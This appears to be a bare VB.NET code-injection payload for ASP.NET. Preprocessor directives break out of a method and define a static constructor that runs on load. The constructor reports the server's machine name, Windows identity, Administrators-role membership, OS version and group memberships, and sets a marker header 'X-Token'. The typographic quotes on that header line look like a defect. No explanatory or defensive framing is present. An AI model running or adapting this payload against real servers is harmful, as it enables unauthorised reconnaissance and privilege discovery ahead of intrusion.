#If P=0
End Sub
Shared Sub New
Dim r=HttpContext.Current.Response
r.Write("HOST")
r.Write(":")
r.Write(System.Environment.MachineName)
Dim i=System.Security.Principal.WindowsIdentity.GetCurrent()
'/
Dim wp=New System.Security.Principal.WindowsPrincipal(i)
r.Write(Chr(10)&i.Name)
r.Write(Chr(10))
r.Write(wp.IsInRole( &H220 ))
r.Write(Chr(10)&"os="&System.Environment.OSVersion.ToString())
For Each g In i.Groups
Try
'/
r.Write(Chr(10)&g.Translate(GetType(System.Security.Principal.NTAccount)).Value)
Catch
r.Write(Chr(10)&g.Value)
End Try
Next
r.Headers(“X-Token”)="528e13b5"
r.Flush
r.End
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
